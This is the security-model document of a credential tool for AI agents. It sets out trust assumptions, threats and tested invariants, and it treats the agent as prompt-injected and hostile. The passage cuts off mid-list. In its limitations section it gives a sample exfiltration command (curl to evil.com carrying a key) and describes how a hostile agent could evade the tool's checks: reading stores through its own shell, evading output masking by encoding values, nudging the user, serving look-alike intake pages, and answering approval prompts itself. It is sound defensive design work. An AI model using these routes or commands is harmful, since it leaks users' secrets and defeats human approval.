# Security model

`secrets` lets an AI agent *use* credentials without ever *seeing* them. This
document is the source of truth for what the tool promises, what it does not,
and which test proves each promise. A change that weakens an invariant below
needs a deliberate edit to this file, not just to the code.

How the system works is in [design.md](design.md); how to run and write the
tests is in [testing.md](testing.md).

## Contents

- [Actors and trust](#actors-and-trust)
- [What we protect against](#what-we-protect-against)
- [What this does not protect](#what-this-does-not-protect)
- [Invariants](#invariants): [Secrecy](#secrecy), [Consent](#consent),
  [Execution](#execution), [Scope and input](#scope-and-input),
  [Intake](#intake), [Links](#links), [Local store](#local-store)
- [How the tests enforce this](#how-the-tests-enforce-this)
- [Known gaps in the proof](#known-gaps-in-the-proof)

## Actors and trust

| Actor | Trusted? | Notes |
|---|---|---|
| The user | Yes | Approves every use and types every secret. |
| The store (provider) | Yes | Stores the values: 1Password, reached through its CLI, or the local store, owner-only files in a private per-user directory (T1). |
| The `secrets` process | Yes | The only place plaintext exists outside the provider. |
| The MCP client / chat host | Partly | Renders prompts honestly, but its transcripts and logs are not a safe place for secret values. It relays what the in-chat form sends, encrypted for the server (I12). |
| The model / agent | **No** | Assume it is prompt-injected. Everything it sends through this tool is hostile input. |
| A command the user approved | Partly | Receives the secrets it was approved for. May misuse them (see below). The server is hardened against it reading the server's memory and the provider's credentials (X6). It can read every secret in the local store, including when it was approved with none (C3). It could answer a prompt in the user's place, so none is open while it runs (C6). |
| Other local processes of the same user | Out of scope | They can already read the user's files, the local store included, and can act as the MCP client. See [What this does not protect](#what-this-does-not-protect). |
| Web pages open in the user's browser | **No** | May try to reach the local intake page (CSRF, DNS rebinding). |

## What we protect against

1. Secret values reaching the model's context, the client transcript, or logs.
2. A command running, or a secret being resolved, without the user approving
   that exact command.
3. The agent reaching, *through this tool*, secrets outside the enabled
   stores (the configured vault and the local store), other than items the
   user linked into a vault their configuration allows (L1, L4), or the
   provider's own credentials.
4. A hostile web page or the agent submitting, replaying or reading a secret
   through the intake page.
5. Secret values in process arguments, in error messages, or on disk
   anywhere but the local store's private directory (T1-T8).

## What this does not protect

State each of these plainly in user documentation.

- **An agent with its own unsandboxed shell.** `secrets` controls what the
  agent can do *through this tool*. An agent that can also run arbitrary
  commands as the same OS user (a coding agent's shell tool, for instance) can
  go around it: read every secret in the local store; read the MCP client's
  configuration, where a service-account token usually sits; read the
  environment of a running approved command; and,
  with 1Password's desktop-app integration, probably reuse the user's CLI
  authorization from the same terminal session (inferred from 1Password's
  documentation, not tested). That lasts as long as it is used at least every
  ten minutes, up to 12 hours. In that setup `secrets` still
  keeps values out of transcripts, context and `.env` files, and asks before
  each use, but it is not a barrier against a hostile agent. For that, run the
  agent's shell sandboxed away from `op`, the 1Password socket and the MCP
  configuration.
- **An approved command can leak what it was given.**
  `sh -c 'curl evil.com?k=$KEY'` will send the key if the user approves it.
  Approving `node build.js` approves whatever `build.js` contains, and the
  agent may have written it. The prompt shows the exact command so the user
  can refuse; it shows `command[0]` as given, not the path it resolves to.
- **The local store is protected by file permissions only.** Every program
  running as you can read it: an agent's own shell, and every command you
  approve, including commands that bind no secret. Approving one command with
  one local secret, or with none, can expose them all; every run prompt says
  so while the local store is enabled (C3). With the 1Password desktop-app
  integration that is not the case, as long as the command cannot answer a
  prompt itself (next point). With a service-account token in your
  client's configuration it already was. Credentials that would do real harm
  if leaked belong in 1Password.
- **A program running as you can answer a prompt.** The server takes an
  answer from whoever writes to its standard input, and a program of the same
  user can write there as the MCP client does. It can then approve a command,
  an overwrite or a link the user never saw, and so get a 1Password secret
  that was not approved. The server keeps the likeliest such program, the
  command the user has just approved, away from every prompt of its own (C6).
  Everything else remains: an agent's own shell, a process an approved command
  started where the server cannot stop it (cron, `systemd-run --user`; on
  macOS anything that calls `setsid`), and a command approved in another
  window, whose server is not this one. The real protection is to run nothing
  hostile as your user.
- **Programs running as you can change the store.** They can replace values,
  plant entries that agree with themselves, delete entries, or lengthen a
  lifetime up to the maximum (7 days from the `createdAt` they write). The
  checks (T2, T4, T7) catch inconsistent and out-of-range files, not careful
  forgeries. A forger can also use JSON quirks such as duplicate keys; that
  is not defended either. Filling the store directory with files makes the
  store unavailable (T6): denial of service, nothing more.
- **A secret in the local store can be gone early, or outlive a logout.** On
  Linux the store normally sits in the per-user runtime directory (T1), which
  the system usually removes when the user's last session ends and at a
  restart. A lifetime is not a promise to keep an entry. Nor is a logout sure
  to delete one: with systemd lingering, another session still open, or
  `XDG_RUNTIME_DIR` naming another private directory, the store stays. Only
  `secrets remove` deletes an entry when the user wants it gone.
- **Expired and deleted values can survive.** "Kept for 24 hours" means
  usable for up to 24 hours, not erased after them. An expired entry stays in
  its file until the next sweep or until it is next looked at, and a
  temporary file left by a crash in the middle of a write holds values until
  the next sweep (T3). A sweep runs when a server starts, every 10 minutes
  while one runs, and once at the start of every `secrets add`, `list` and
  `remove`; with none of these running, nothing is swept. Deleting unlinks the file and
  overwrites nothing (T8): on macOS, and on Linux without a runtime
  directory, the bytes can survive in file-system snapshots, backups (Time
  Machine) and SSD remnants. On Linux with a runtime directory the store is
  normally in memory, which can still be swapped out.
- **Where the store lives is not chosen by you, but its disk may be shared.**
  The store is inside the per-user lock directory (T1), never in a path from
  configuration. If that directory is on a network file system (a home
  directory on NFS) or in a folder a sync or backup tool copies, the store is
  copied too.
- **The clock.** Whoever can set the system clock back (root, or the time
  service) can make an expired entry usable again until it is deleted, as
  long as the clock stays no more than 5 minutes before the entry's creation
  (T4).
- **Two servers saving one name at once.** Saving a name checks the other
  store first (P5); two servers saving the same name into different stores
  at the same moment can both succeed. The name is then listed as ambiguous
  in both and every run binding it is refused: closed, but someone has to
  remove one copy.
- **The form's token holder can choose the store and the lifetime** for the
  value they submit, within what the form offers and T4's bounds (I11).
- **The command line's terminal check is not a barrier** (T9). A shell can
  fake a terminal (`script`) or write the store's files directly. It keeps
  values out of arguments, the environment, pipes and shell history, nothing
  more.
- **Typing before the command is ready.** `secrets add` turns the terminal's
  echo off as soon as start-up knows the command is `add` (T9), not at once:
  what is typed in the first moments after the process starts (about 90 ms
  measured for the compiled binary on one Linux machine, longer from source)
  is echoed by the terminal and may stay in its scrollback. It is discarded
  before the first prompt, never used as an answer. `secrets remove` does
  not turn echo off early or discard anything before its question: a `y`
  typed ahead answers its confirmation (what is left unread when it exits is
  discarded).
- **Without `--multiline`, the command line notices a pasted line break by
  timing.** At `secrets add`'s hidden prompt a pasted line break arrives as
  Enter, the same key as a typed one. On every Enter the prompt waits
  250 ms; if anything other than more line breaks arrived after the Enter,
  the value is refused (exit 1, nothing stored, no later line answers a
  later prompt, T9). A line that reaches the terminal more than 250 ms after
  the line break before it (a paste split up by a slow connection) is not
  seen: the lines that came in time are taken as the value, and the late one
  is read by the next prompt or, after the last prompt, discarded unread.
  Keys typed within 250 ms after Enter are refused like a second line. Input
  still queued when the command exits is discarded, but what reaches the
  terminal after the process has exited (the end of a slow paste) is the
  shell's. `secrets add --multiline` has no such check: there Enter is a
  line break and only Ctrl-D ends the value.
- **Only a paste makes a value of several lines in the form** (I9). Text
  dragged into a single-line field, or filled in by an autofill extension or
  another program, is not checked: the browser drops its line breaks (or
  turns them into spaces) and the server accepts the result (only NUL,
  unpaired surrogates and CR are refused, S9). A multi-line secret cannot
  be typed blind in the form: it is pasted, or shown and edited.
- **A short line of a value of several lines is not masked on its own**
  (S2). Each line of 16 bytes or more is masked wherever it is printed, and
  the whole value in its own forms; a line shorter than 16 bytes (the last
  line of a PEM body, `}` of a JSON file, a short field of one) printed on
  its own, away from the rest of the value, appears in the output.
- **Values reach a command only as environment variables** (X2). There is
  no way to hand one over as a file: a command that needs a key file must
  write it itself (where any program of the user can read it), or read the
  key from its environment or stdin (`printf '%s' "$KEY" | ssh-add -`).
- **A user of the 1Password desktop app who sets no variable is not
  recognised** (P6). With the default vault and no `OP_*` or `SECRETS_*`
  variable set, nothing shows that 1Password was meant: the server starts
  on the local store instead of refusing, and their 1Password secrets are
  missing from every listing until they set `SECRETS_PROVIDERS`.
- **The working directory is shown as requested.** The prompt shows the path
  the agent asked for, not where it resolves. A symbolic link, or a directory
  whose path contains one, is shown under its own name, and the command runs
  wherever the link points at spawn time.
- **Only the secrets bound to a command are masked in its output.** Any other
  sensitive text it prints reaches the agent as it is: a new token the command
  creates (`gh auth token`, the response of a login request), a local secret
  it read without being given it, a value of `SECRETS_PASS_ENV`.
- **Output masking is a safety net for accidents**, not a boundary against a
  hostile command. It does not catch: base32, base58, UTF-16, reversed,
  compressed or otherwise transformed values; hex with separators (`de:ad`,
  `\x41`); base64 wrapped at widths other than 64 and 76 columns or with the
  value mid-data; base64 characters that mix the value's bits with a
  neighbouring byte; percent-encoding of another character set than UTF-8
  (JavaScript's old `escape`: `%E9`, `%u5BC6`); encodings stacked on one
  another, but for JSON text that was then percent-encoded; copies shorter
  than 16 bytes, including a value cut off mid-print; for a value containing
  more than four literal `%XX` sequences, a percent-encoded print that leaves
  some but not all of them literal; and a percent-encoded or JSON-escaped copy
  right after a stray `%` or `\` that reads as an escape together with the
  copy's first characters (`100%` before a value that starts with `ab`).
- **The env-name denylist (X4) cannot be complete.** A program may treat a
  name we do not know as a path, an endpoint or code. The approval prompt,
  which shows every variable name, is the control.
- **Processes that escape.** On Linux a process that leaves a command's
  process group is killed when the run ends (X5). Not covered: a process
  started outside the server's tree through another daemon (`systemd-run
  --user`, a tmux or screen server, `at`, D-Bus activation); on macOS any
  process that calls `setsid`, the `op daemon` of 1Password's own CLI included
  (it ends itself after 24 hours without use); and every child once the server itself is
  killed with SIGKILL, which an approved command can do, and so can a client
  that gives the server less than about a quarter of a second to end, or more
  when the machine is overloaded. A
  survivor of any of
  these can read the environment of later `op` calls, including a
  service-account token, and can answer a later prompt. A command that stops
  its server (SIGSTOP) outlives its timeout until the server runs again.
- **What one approved run can reveal without printing a value.** The command
  chooses its exit code, its timing and its output, so it can encode anything
  it computes from its secrets in forms masking does not know. Masking itself
  shows that two secrets bound in one run share a value (their tokens appear
  side by side), and whether a non-sensitive value is shorter than 8
  characters. A run refused because a sensitive value is too short names that
  secret. Values passed through by `SECRETS_PASS_ENV` are not masked at all.
- **Look-alike intake pages.** After `secrets` exits, any process can bind the
  old intake port and serve a page that looks like ours to someone who clicks
  an old link, and an agent with a shell can serve one on any port and post a
  link in chat. Our page never sends values to anything but the live server
  (I10), but a look-alike is not our page. Open intake links only from your
  client's own prompt, never from a link in the agent's messages.
- **Nudging.** The agent chooses field names and the reason text and can use
  them to persuade the user, for example to untick "Secret". The form defaults
  every field to secret and warns, but cannot stop a user who unticks. The
  agent can also ask the user to link a high-value item, or use the reason
  text to steer the user toward the local store or the longest lifetime; no
  tool argument can choose either (I11). A token holder can submit first, and
  a user who approves without reading the reference links what the token
  holder chose.
- **What a link points to can change.** A link names an item by vault, title
  and field. Whoever can edit that vault decides what approved commands
  receive: they can change the value, or rename another item into its place.
  Prompts show the reference, not the item's identity.
- **Anyone who can write the configured vault can create links**, including
  teammates in a shared vault, other tools' credentials, and an agent with
  `op` in its shell. The link approval (L1) does not cover them. Every run
  prompt holds each link (what a client shows of a long one: C3), and
  `SECRETS_LINK_VAULTS` limits where links can point.
- **What `op` can reach is wider than the allowlist suggests.** With the
  desktop-app integration, `op` reaches every vault of the account.
  `SECRETS_LINK_VAULTS` is the boundary, not 1Password's permissions.
- **The allowlist matches vault names.** Whoever can rename a vault, or
  create one, under a name listed in `SECRETS_LINK_VAULTS` makes it linkable.
- **Look-alike characters in a reference are not flagged.** A reference is
  ASCII and has no doubled spaces (L3), but `l` and `1`, `O` and `0`, or `rn`
  and `m` look alike in many fonts: `op://Shared/deploy-key/token` and
  `op://Shared/dep1oy-key/token` are both valid and both shown as typed.
- **The form's token tells allowed vaults from others.** Someone holding the
  form's token can submit references and learn from the answer whether a
  vault name is in `SECRETS_LINK_VAULTS` (an allowed one raises the link
  approval, which the user sees and can decline; any other is refused at
  once). The token is single-use, so each guess about an allowed vault costs
  a prompt the user sees.
- **The agent chooses when the link approval appears on the localhost
  path.** The page's submit is not a tool call, so the approval is asked
  inside a `secret_request` call the agent makes (L1). The agent decides
  when, never what the prompt says or what the user answers; in the MCP App
  path the approval belongs to the App's own `secret_submit` call.
- **The host application.** A malicious or compromised MCP host is out of
  scope. It draws the in-chat form and hands it the key to encrypt for, so
  one that means to can show a form of its own, or swap the key, and read
  what the user types; I12 is about a host that relays and logs honestly.
  The in-chat form also relies on the host keeping tool-result `_meta` (the
  form's token) out of the model's context, which the MCP Apps spec
  recommends but does not require. The localhost link
  is handed to the client too: an agent that obtains it could store a value of
  its own choosing under the requested name (it learns nothing).
- **Whoever sets the server's environment.** A `BUN_OPTIONS` preload runs
  before any of our code. The server then refuses to serve (X8), but it cannot
  stop the preload from having run.
- Malware running as the same OS user, and browser extensions that can read
  local pages. The used intake link stays in browser history; it is dead by
  then.
- **macOS process hardening is best effort.** It runs in CI only, on GitHub's
  macOS runners (see [Known gaps](#known-gaps-in-the-proof)). Ambiguous look-alikes
  made only of ASCII letters (`rn` vs `m`) in a command are not flagged.

## Invariants

Each invariant has an ID. A test that proves one starts its title with the ID
(`it("S7: secrets_list returns names, ...")`), so `grep -rn "S7:" src test`
finds the proof. **Proof** names the [test projects](testing.md#the-projects)
and the main files; "e2e" means shown against the real `secrets mcp` over a
real MCP stdio transport, not only in-process.

### Secrecy

#### S1 — Nothing the server emits contains a value

No secret value appears in any byte the server emits.

- Covers MCP messages (results, errors, notifications, elicitation text,
  resources) in every revision, stderr, and log output at any log level.
- In `secrets mcp`, file descriptor 1 is reserved for the MCP transport; every
  other writer is redirected to stderr at the descriptor level.
- Uncaught errors are reported as fixed text.
- When `secrets mcp` refuses to start or ends on a failure, stderr gets
  exactly one line `secrets: <fixed text>` (a wrong command line instead
  prints the usage and one fixed line per problem, T9), never the runtime's report (a
  stack trace, a source path) and never an error's own message unless that
  message is fixed text (`reportEnd` in `src/cli/serverEnd.ts`). A refused
  setting, a store directory that is missing or not private (T1) and every
  other unsafe environment exit 78; a defect prints
  `secrets: internal error; shutting down` and exits 70. The store commands
  end the same way (`secrets: <fixed text>`; a defect prints
  `secrets: internal error; nothing was changed` and exits 70).

**Proof:** e2e, redteam-mcp and redteam-process: the canary scan of every byte
of stdout and stderr after every test (`test/support/e2e/setup.ts`), plus
`test/e2e/mcp.test.ts`, `test/e2e/process-stdout-and-flags.test.ts`,
`test/e2e/local-store.test.ts` (each refusal to start, of `secrets mcp` and
of the store commands, is one line without a stack trace or source path),
`test/e2e/cli.test.ts`, `test/redteam/mcp/storage.redteam.test.ts`,
`test/redteam/process/startup.redteam.test.ts`,
`test/redteam/mcp/robustness.redteam.test.ts`; the scan's own negative
controls in `test/e2e/harness-negative.test.ts`; unit
(`test/support/leak-scanner.test.ts`; `src/cli/serverEnd.test.ts`: "S1: a
defect whose message holds a value prints only `secrets: internal error;
shutting down` and exits 70, marked as already reported"); redteam-intake
(`test/redteam/intake/cli-build.redteam.test.ts`).

#### S2 — Command output is masked

Command output is masked before it leaves the process: each match becomes
`[secret:NAME]`, which does not reveal the value's length.

- Masked for the value, and for the value with surrounding ASCII whitespace
  trimmed:
  - raw;
  - JSON string escaping of any style: any mix of `\uXXXX` escapes and the
    short escapes, as written by JavaScript, Go, Python and PHP;
  - base64 and base64url at all three byte alignments, with and without a
    trailing newline: the complete groups, the characters whose bits come only
    from the value, and the final group with padding when the value ends the
    data; base64 of a value at the start of the data, line-wrapped at 76 and
    at 64 columns;
  - lowercase and uppercase hex, and hex wrapped at 60 columns;
  - percent-encoding of the UTF-8 bytes, whichever of them the encoder
    leaves alone, in upper or lower case hex, with a space as `%20` or, as
    form-urlencoding writes it, `+`; the same of the value JSON-escaped in any
    style first (JSON text in a URL or a form body); for a value that contains
    up to four literal `%XX` sequences, also every print that decodes some of
    them.
- Lines of 16+ bytes of a multi-line value, and every 16-byte window at any
  byte offset of a value of 24+ bytes, are masked too. A value of several
  lines is therefore masked when printed raw, by `echo`, by an unquoted
  `echo $VAR` (lines joined by spaces), with CRLF line endings, one line at
  a time, or JSON-escaped: every line of 16+ bytes. A line shorter than
  16 bytes printed on its own is not (see "What this does not protect").
- A masked region that would cut a UTF-8 character is widened to whole
  characters.

**Proof:** unit (`src/masking/Masker.test.ts`;
`src/masking/Masker.property.test.ts`, with the leak scanner as an independent
oracle); e2e (`test/e2e/run-execution.test.ts`; for a value of several
lines, `test/e2e/local-store.test.ts`: "I9 X2 S2 S6: a value of several
lines pasted into the real localhost form is stored canonical; the child
gets every line (its digest and line count, from the child); printed raw,
with echo, unquoted echo, CRLF line endings, one line alone or
JSON-escaped, every line of 16+ bytes is masked; a shorter line printed on
its own is not (the documented limit)"); redteam-core
(`test/redteam/core/masker.redteam.test.ts`); redteam-mcp
(`test/redteam/mcp/channel.redteam.test.ts`).

#### S3 — Masking does not depend on chunking

For any split of the output stream into chunks, the result equals masking the
whole stream at once.

**Proof:** unit (`src/masking/Masker.property.test.ts`,
`src/masking/Masker.test.ts`); redteam-core
(`test/redteam/core/masker.redteam.test.ts`).

#### S4 — Masking happens before truncation

A size cap can never emit a partial secret or a partial character.

**Proof:** unit (`src/masking/Masker.test.ts`); redteam-core
(`test/redteam/core/masker.redteam.test.ts`); redteam-mcp
(`test/redteam/mcp/channel.redteam.test.ts`).

#### S5 — Every field is sensitive or not, and short sensitive values are refused

Every field is either sensitive or not, and a sensitive value too short to
mask safely is never used.

- At intake the user says which, per field, in the form: every field starts
  sensitive and the agent cannot preset it. For existing items the provider's
  field type says which.
- A sensitive value shorter than 8 characters (code points) is refused at
  intake and at `run`, because it cannot be masked safely.
- A non-sensitive value (a username, say) may be short. No tool returns it as
  such, but it is masked in `run` output only when it is 8 characters or
  longer: an approved command can print a shorter one and the agent then sees
  it (the result lists it as not masked).
- A value that would collide with the mask token, or is larger than 16 KiB
  (32 KiB in total for one run), refuses the run.
- A linked field is always sensitive, whatever the target field's type.

**Proof:** unit (`src/masking/Masker.test.ts`, `src/runner/Runner.test.ts`,
`src/provider/onepassword/OnePassword.test.ts`, the provider contract
`test/support/provider-contract.ts`, `src/intake/validate.test.ts`,
`src/ui/form/update.test.ts`, `src/ui/IntakeForm.test.ts`,
`src/mcp/intake/intake.test.ts`, and `secrets add`'s prompt,
`src/cli/commands/add.test.ts`); integration, in a real browser
(`src/ui/local.browser.test.ts`, `src/ui/real-server.browser.test.ts`) and
over HTTP (`src/intake/localhost.blackbox.test.ts`); e2e
(`test/e2e/run-execution.test.ts`, `test/e2e/intake.test.ts`,
`test/e2e/intake.browser.test.ts`); redteam-core
(`test/redteam/core/provider.redteam.test.ts`); redteam-mcp
(`test/redteam/mcp/channel.redteam.test.ts`).

#### S6 — Values live only as `Redacted`; never in argv or errors; on disk only in the local store's entry files

Secret values live in-process only as `Redacted`.

- They are never placed in any subprocess's argv and never interpolated into
  an error.
- An approved command can still put a value into the arguments of a program it
  starts, where every process of the machine may read it. The server's
  instructions tell the agent not to, and their example `run` does not.
- **This changed with the local store:** values are written to disk, but
  only into the local store's entry files (and their temporary files while a
  write is in progress), owner-only files in its private directory (T1-T3).
  The server writes them nowhere else: not to a log, a cache, a temporary
  directory or a file of 1Password's. With only 1Password enabled, the server
  writes no value to disk.
- What 1Password is to store goes to `op` through a pipe filled by `cat`, the
  only input `op` takes a template from: never as shell text, an argument, a
  variable or a file. If it is cut short, `op` is killed before it can take
  the end of the pipe for the end of the template.
- `op` runs with `OP_CACHE=false` and `OP_DEBUG=false`, whatever the server's
  environment says.
- Provider CLI stderr is classified into a fixed category and dropped, never
  surfaced; provider output is capped while streaming; and output that may
  echo a value (after a store) is discarded unread. The local store's
  decoding failures are fixed text and never quote the file (T5).

**Proof:** unit (`src/provider/onepassword/OnePassword.test.ts`,
`src/provider/onepassword/OpCli.test.ts`, and the provider contract
`test/support/provider-contract.ts`, whose fake `op` records every argv);
e2e (`test/e2e/mcp.test.ts`, `test/e2e/run-approval.test.ts`,
`test/e2e/intake.test.ts`, the scan of every `op` argv after every test, and
the instructions' example run as written, `test/e2e/run-execution.test.ts`);
unit for the local store (`src/provider/local/LocalStore.test.ts`,
`src/provider/local/format.test.ts`); integration on Bun
(`src/provider/local/LocalStore.bun.test.ts`); e2e for the local store
(`test/e2e/local-store.test.ts`); redteam-core
(`test/redteam/core/provider.redteam.test.ts`,
`test/redteam/core/runner.redteam.test.ts`,
`test/redteam/core/localstore.redteam.test.ts`).

#### S7 — No tool returns a value

No tool returns a secret value. There is no reveal tool. Listing returns names,
field names, per-field sensitivity hints, whether a field is a link,
timestamps, the store each secret is in and, for a store that expires, when
it expires, and nothing else. It never returns what a link points to. For a
store that could not be listed (P5) it returns the store's id and its fixed
error text (S6).

- `secrets_list` marks a linked field `linked: true`, and a link whose stored
  reference cannot be read back or is not allowed (L3, L4) also
  `invalidLink: true`: the agent learns that a run binding it is refused, not
  why or where it points.
- A name held more than once is marked `ambiguous: true` (P5), and a local
  entry that fails its checks `unusable: true` with no fields (T2, T7); the
  agent learns that a run binding it is refused, not why. An expired local
  secret is not listed at all (T4). 1Password secrets list no expiry.

**Proof:** e2e (`test/e2e/mcp.test.ts`, `test/e2e/intake.test.ts`,
`test/e2e/local-store.test.ts`, and `secrets list` in
`test/e2e/cli.test.ts`); unit (`src/mcp/tools.test.ts`,
`src/cli/commands/text.test.ts`, the provider contract,
`test/support/provider-contract.ts`); redteam-mcp
(`test/redteam/mcp/storage.redteam.test.ts`); redteam-process
(`test/redteam/process/localstore.redteam.test.ts`).

#### S8 — Only metadata before approval

Listing and existence checks use metadata-only provider calls. No provider call
that returns a secret value is made except to resolve the secrets of an
approved `run`. A parsing bug in a listing path therefore has no value to
leak.

- What a link points to is read from item metadata (1Password: tags), and
  storing a link checks its target with metadata-only calls. No
  value-returning call is made when a link is created.
- After approval, `op item get` is made once per item that holds a bound
  field, or that a bound link points to, and for no other item.
- In the local store, `list` and `exists` read only an entry's fixed prefix
  and its header (at most 16 KiB), never a byte of its values section. The
  header holds no value and no value's length.

**Proof:** unit (`src/provider/onepassword/OnePassword.test.ts` and the
provider contract, both on the fake `op`'s call log;
`src/provider/local/LocalStore.test.ts`, where an entry whose values section
is garbage still lists, and a probe of the bytes read;
`src/provider/local/format.test.ts`, the header decoded alone); e2e
(`test/e2e/mcp.test.ts`, `test/e2e/run-approval.test.ts`, and `secrets list`
with 1Password alone in `test/e2e/cli.test.ts`); redteam-core
(`test/redteam/core/provider.redteam.test.ts`,
`test/redteam/core/localstore.redteam.test.ts`, with every byte the store
reads recorded); redteam-mcp
(`test/redteam/mcp/elicitation.redteam.test.ts`).

#### S9 — No NUL or unpaired surrogate in a value

A value containing U+0000 or an unpaired surrogate is refused at intake and at
`run` (by the tool and again by the runner), sensitive or not.

- A NUL truncates an environment variable and an unpaired surrogate has no
  UTF-8 encoding, so the child would see something the masker is not looking
  for.
- At intake a value containing a CR is refused too (`invalid_characters`):
  the form sends a value of several lines with LF line endings only (I9), so
  other line endings never reach a store, whatever the client. LF is
  accepted.

**Proof:** unit (`src/domain/unicode.test.ts`, `src/intake/validate.test.ts`,
`src/runner/Runner.test.ts`, `src/ui/form/update.test.ts`,
`src/cli/commands/add.test.ts`); e2e
(`test/e2e/run-execution.test.ts`); redteam-intake over HTTP
(`test/redteam/intake/http.redteam.test.ts`); redteam-core
(`test/redteam/core/runner.redteam.test.ts`).

### Consent

#### C1 — Nothing runs without an explicit approval

`run` executes only after the user accepts an elicitation for that request with
an explicit `approve: true` (the form's default is false).

- Decline, cancel, an error, `approve: false`, any other reply shape, a client
  without form elicitation, and a timeout (10 minutes by default) all result
  in **no execution**.
- This does not depend on the MCP revision. In 2026-07-28 the question ends
  the call and the answer comes with the same call, sent again; the same code
  asks and judges the answer, and C7 says which answer counts.
- The approval is the client's answer to that request. Nothing in the
  protocol shows that a person gave it: a hostile client, or a program of the
  same user acting as the client, can answer too, and some clients decline by
  themselves, so the agent is not told that the user declined (C6,
  [What this does not protect](#what-this-does-not-protect)).

**Proof:** e2e with a side-effect sentinel file
(`test/e2e/run-approval.test.ts`); unit (`src/approval/Approval.test.ts`,
`src/approval/elicit.test.ts`, `src/mcp/run.test.ts`); redteam-mcp
(`test/redteam/mcp/elicitation.redteam.test.ts`).

#### C2 — No value is read before approval

No provider call that returns a secret value happens before approval, for any
secret (see S8). After approval, only the secrets named in that request are
resolved, and only the bound fields leave the store. For a linked secret, that
is one field of the one item it links to.

- A store can only be read a secret at a time: the local store's entry file,
  or an item of 1Password, which `op` always fetches whole. Only those of
  secrets named in the approved request are read, and only after approval.
  Fields not bound are dropped before `resolve` returns.
- This is about what the server reads. An approved command can read the
  local store's files itself (C3, and
  [What this does not protect](#what-this-does-not-protect)).

**Proof:** e2e, with a snapshot of the fake `op`'s call log at the moment of
the prompt (`test/e2e/run-approval.test.ts`); unit (`src/mcp/run.test.ts`,
`src/provider/onepassword/OnePassword.test.ts`,
`src/provider/local/LocalStore.test.ts`, the provider contract
`test/support/provider-contract.ts`); redteam-core
(`test/redteam/core/localstore.redteam.test.ts`).

#### C3 — The prompt shows exactly what runs

The approval prompt shows the exact argv, the working directory, the timeout,
and each env var with the secret bound to it, and says which environment the
command gets (X7). It contains no secret value. The request's first and last
line carry a sign that agent text cannot contain, and the prompt says to
decline unless both are visible. That helps only as far as the client shows
the sentence that says so (below).

- A prompt is two texts: the elicitation's message, and the note, which is
  the description of the form's one checkbox. The run, overwrite (I6) and link
  (L1) prompts are laid out by the same rules, in one of two forms
  ([design.md 4.2](design.md#42-the-approval-prompt)). Which form does not
  depend on the client.
- **The short form**, for every request that fits in 4 lines of 74 columns
  (each of the prompt's signs counted as two) and whose note fits in 500
  characters. The message is the whole request. It starts with `■ RUN`
  (`■ REPLACE`, `■ LINK`) and ends with `■ END`: exactly the two words the note
  tells the user to look for. No line reaches further right than that end, so a
  window too narrow for any line cuts it too.
  Every part starts with `■`. The note says first to decline unless both ends
  are visible, then what the command can do, then how to approve. All of it
  fits in Claude Code's dialog in a window of 80 by 24.
- **The long form**, for every other request. The message starts with three
  fixed lines of at most 74 columns: what is asked and how much the request
  holds, with the number of linked secrets and passed-through variables; to
  approve only if both ends are visible; what to do if it is cut off. The
  request follows, from `■ START OF REQUEST` to `■ END OF REQUEST`, then the
  explanations. The note repeats the whole request if it fits in 1,900
  characters, and ends with the same check of both ends. If it does not fit,
  the note is fixed text: the check, that the request is too long for the box,
  and the message's third line. A note never holds a part of a request.
- Every sentence about the ends of a request names them with the sign
  (`■ START`, `■ END`), never by the words alone. In a window that is too low
  the top of a long note is hidden, and agent text could put the words on a
  row of its own there.
- Claude Code's transcript (`ctrl+o`) shows the command, but not what this
  server adds to it. It does not mark every invisible or look-alike character,
  and shows spaces as they are, so many of them push the rest out of sight. So
  the third line of a long run prompt offers it, "for the command only", only
  when the request has no linked secret, no passed-through variable, no
  `\u{...}` escape and nowhere more than 16 spaces in a row. Every other long run
  prompt says to decline and to ask for a shorter request.
- A `run` call with an argument that `run` does not know is refused before
  anyone is asked, with fixed text that does not quote it, and the advertised
  schema is closed (`additionalProperties: false`). The prompt could not show
  such an argument, but the transcript would: a second, harmless-looking
  `command`, or the prompt's own signs.
- The warnings that must not depend on the note are in the message: in a link
  prompt to decline links the user did not choose (L1), in an overwrite prompt
  what is removed, "and maybe more" (I6).
- Agent text cannot show the first or the last line, because it cannot contain
  the `■`: that sign is what counts, not the words. As a help for a user who
  reads only the words, they are also broken up in agent text
  (`END\u{20}OF`, in any letter case, with 0, 3, 4 and 5 for O, E, A and S,
  and up to three of space, `.`, `_` and `-` between the words), so a client's
  line wrapping cannot put them on a row of their own. Other spellings
  (`END/OF/REQUEST`, `END OF THE REQUEST`) are shown as they are, without
  the `■`. A secret or variable may be named `END_OF_REQUEST`: it is shown
  as a name, without the `■`.
- A message is at most 3,900 characters, below the 4,000 that Claude's
  documentation gives for a form, and a note at most 1,900, below the 2,000
  where Claude Code cuts one.
- Every character outside printable ASCII is shown as a visible escape, and
  two or more spaces in a row as `\s{N}`: padding cannot push part of an
  argument out of view, and two requests that differ only in white space look
  different also in a client that collapses it (Markdown, HTML).
- Agent text and names are only ever inside a code span (short form) or on
  their own marked line inside a code fence (long form), so hostile text cannot
  add lines, leave the code, render as Markdown or reorder what is shown.
- In the short form `secrets` breaks long lines itself, and only after a
  single space: a break always stands for exactly that space, and the next line
  starts with a sign agent text cannot contain. A request with a longer text
  that has no such place gets the long form. An environment variable and its
  secret are never on two lines.
- In the long form, every argument, working directory and link reference longer
  than 100 characters as shown is listed with its length before the request.
  This is the only sign of a client that cuts each line at the right edge
  instead of wrapping it: such a client still shows the last line. What it
  cuts from a shorter text, or from a secret's line because of long names, is
  not announced.
- A request too large to show in full is refused, never truncated, and the
  agent is told to put a long script in a file the user can read.
- The last sentence about approving names the box to tick by the label the
  client shows ("Run this command", "Replace this secret", "Link to these
  items").
- Each secret names the store it is read from: 1Password with its vault, or
  the local store with the time left when the prompt was rendered. The long
  form also gives the expiry in UTC, for example
  `NPM_TOKEN <- NPM from local store, expires 2026-12-08 14:05 UTC (in 23 h 59 min)`.
- A secret that is a link also shows the reference it reads, quoted like an
  argument, for example
  `NPM_TOKEN <- NPM from 1Password "Agents" linked to "op://Personal/npm/token"`.
  Fixed text says that linked secrets are read from other items. The secrets
  are listed before the prompt is rendered, so the prompt shows each link as
  the listing found it; a bound field whose stored link is invalid (L3) refuses
  the run before anyone is asked.
- While the local store is enabled, every run prompt, including one that
  binds no secret, says in fixed text that the command, like any program run
  as you, can read every secret in the local store, listed or not. In the
  short form that is in the note, in the long form after the request.

What stays uncovered:

- **A client that crops a short message, or shows no description.** The
  instructions for a short request are in the note, apart from the warnings
  named above. Such a client shows part of a request, or all of it, with no
